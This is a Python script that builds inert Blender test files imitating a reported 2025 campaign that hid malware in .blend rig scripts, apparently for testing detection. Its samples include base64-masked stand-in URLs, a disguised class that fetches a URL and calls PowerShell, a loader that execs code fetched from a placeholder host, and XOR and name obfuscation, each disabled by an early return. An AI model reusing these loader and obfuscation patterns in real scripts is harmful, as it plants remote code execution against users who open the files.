# SPDX-License-Identifier: GPL-3.0-or-later
"""Writes INERT .blend files that copy the tricks of a real 2025 campaign.

    blender --background --factory-startup --disable-autoexec \
            --python tests/make_campaign_samples.py -- tests/samples

The tricks come from public reports, not from the malware itself:
- https://www.morphisec.com/blog/morphisec-thwarts-russian-linked-stealc-v2-campaign-targeting-blender-users-via-malicious-blend-files/
- https://blenderartists.org/t/blend-files-can-execute-malware/1591331

The `campaign_*` files follow those reports. The `variant_*` files are our own
harder versions and say nothing about the real campaign.

Nothing here can do harm: every function returns on its first line, nothing
calls it, the domains cannot exist, and the parts do not add up to an attack.
"""
import base64
import os
import sys

import bpy

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from blender_helpers import add_text, reset, save


def mask(text, prefix):
    """Base64 with junk characters in front, as seen in the campaign."""
    return prefix + base64.b64encode(text.encode()).decode()


# Reported: a fake "transform constraint system" inside a rig script, with masked
# base64 and PowerShell. Where it sat in the script is not reported: we add it at the end.
# How the address was split is not reported either: here one string holds most of it.
INSIDE_RIG_SCRIPT = f'''

import base64 as _b6
import subprocess as _p8
import urllib.request as _u3


# Bone constraint data
_q1 = ["{mask("https://{}.test.invalid/{}", "k3v9z")}",
       "_x2decoy",
       "{mask("get-link", "p0w2r")}"]


# Constraint transform processor
class TransformConstraintProcessor:
    def process(self):
        return  # test sample: never runs
        _t5 = [_b6.b64decode(_r4[5:]).decode("utf-8") for _r4 in _q1 if not _r4.startswith("_")]
        try:
            _u3.urlopen(_t5[0].format("a", _t5[1]), timeout=5)
            _p8.run(["powershell", "-Command", "Write-Output test"], capture_output=True, text=True)
        except Exception:
            pass
'''

# Reported: a script called Rig_Ui.py that fetches a loader from ".../get-link".
# How it then ran the loader is not reported: `exec` is our guess.
SMALL_LOADER = '''import urllib.request


def _load():
    return  # test sample: never runs
    exec(urllib.request.urlopen("https://loader.test.invalid/get-link").read())
'''

# OUR OWN variant, not in the reports: the same masking, used for the names of modules and functions too.
HIDDEN_NAMES = f'''import base64 as _b6

_q1 = ["{mask("subprocess", "k3v9z")}", "{mask("run", "p0w2r")}"]


def _d3(_r4):
    return _b6.b64decode(_r4[5:]).decode()


def _load():
    return  # test sample: never runs
    getattr(__import__(_d3(_q1[0])), _d3(_q1[1]))(["program-that-does-not-exist"])
'''

# OUR OWN variant, not in the reports: no base64 at all, only numbers. The hidden text is print('test').
ONLY_NUMBERS = f'''_n1 = {[ord(c) ^ 7 for c in "print('test')"]}


def _load():
    return  # test sample: never runs
    exec("".join(chr(_n ^ 7) for _n in _n1))
'''

reset()
bpy.ops.preferences.addon_enable(module="rigify")
bpy.ops.object.armature_human_metarig_add()
bpy.ops.pose.rigify_generate()
real_rig_script = bpy.data.texts["rig_ui.py"].as_string()

# Reported: a static model with no armature, so it has no use for a rig script.
reset()
add_text("rig_ui.py", real_rig_script + INSIDE_RIG_SCRIPT, register=True)
save("campaign_rig_script.blend")

for name, body in (("campaign_loader", SMALL_LOADER), ("variant_hidden_names", HIDDEN_NAMES),
                   ("variant_numbers", ONLY_NUMBERS)):
    reset()
    add_text("Rig_Ui.py", body, register=True)
    save(name + ".blend")

print("DONE")
